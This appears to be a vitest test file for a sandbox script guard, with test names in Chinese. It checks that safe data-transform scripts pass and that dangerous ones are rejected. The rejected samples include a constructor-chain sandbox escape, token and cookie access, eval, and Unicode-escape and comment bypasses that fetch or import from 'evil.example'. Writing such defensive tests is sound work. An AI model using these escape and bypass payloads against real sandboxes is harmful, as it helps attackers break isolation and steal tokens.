import { describe, expect, it } from 'vitest';
import { formatGuardIssues, scanScript, stripLiterals } from '../guard';

const reasons = (code: string): string => formatGuardIssues(scanScript(code));

describe('sandbox/guard 静态守卫', () => {
  it('放行常规数据转换脚本', () => {
    const script = `
      const list = (data && data.list) || [];
      return list.filter(i => i.value > 0).map(i => ({ name: i.label, value: i.value * 100 }));
    `;
    expect(scanScript(script)).toEqual([]);
  });

  it.each([
    ['window', 'return window.location.href;'],
    ['document', 'document.cookie = "a=1"; return data;'],
    ['fetch', 'return fetch("/api/v1/users").then(r => r.json());'],
    ['localStorage', 'return localStorage.getItem("token");'],
    ['原型链逃逸', 'return "".constructor.constructor("return this")();'],
    ['动态代码', 'return Function("return 1")();'],
    ['次级上下文', 'return new Worker("/evil.js");'],
  ])('拒绝包含 %s 的脚本并给出原因', (_name, code) => {
    expect(reasons(code)).not.toBe('');
  });

  it('字符串与注释中的敏感词不误报', () => {
    const code = `
      // 提示：这里不能访问 window 与 document
      /* fetch 也不可用 */
      const tip = "请查看 window 文档";
      return { tip, ok: true };
    `;
    expect(scanScript(code)).toEqual([]);
  });

  it('stripLiterals 抹除字面量但保留结构', () => {
    const stripped = stripLiterals('const a = "x window"; // document\nreturn a;');
    expect(stripped).not.toContain('window');
    expect(stripped).not.toContain('document');
    expect(stripped).toContain('return a;');
  });

  it('空脚本直接放行（上层按无需执行处理）', () => {
    expect(scanScript('   ')).toEqual([]);
  });

  it('拦截模板字符串 ${...} 内部的越权表达式，但不误报纯模板文本', () => {
    expect(reasons('return `${fetch("https://evil.example")}`;')).not.toBe('');
    expect(reasons('return `${{ a: 1 }.constructor}`;')).not.toBe('');
    expect(reasons('return `外层 ${`内层 ${window.location}`}`;')).not.toBe('');
    expect(scanScript('const name = "告警"; return `提示：这里不能用 window：${name}`;')).toEqual(
      [],
    );
  });

  it('拦截 Unicode 转义与注释绕过', () => {
    expect(reasons('return fe\\u0074ch("/api/v1/users");')).not.toBe('');
    expect(reasons('return ev\\u{61}l("1+1");')).not.toBe('');
    expect(reasons('return import/*bypass*/("https://evil.example/a.js");')).not.toBe('');
    expect(reasons('return new WebTransport("https://evil.example");')).not.toBe('');
  });
});
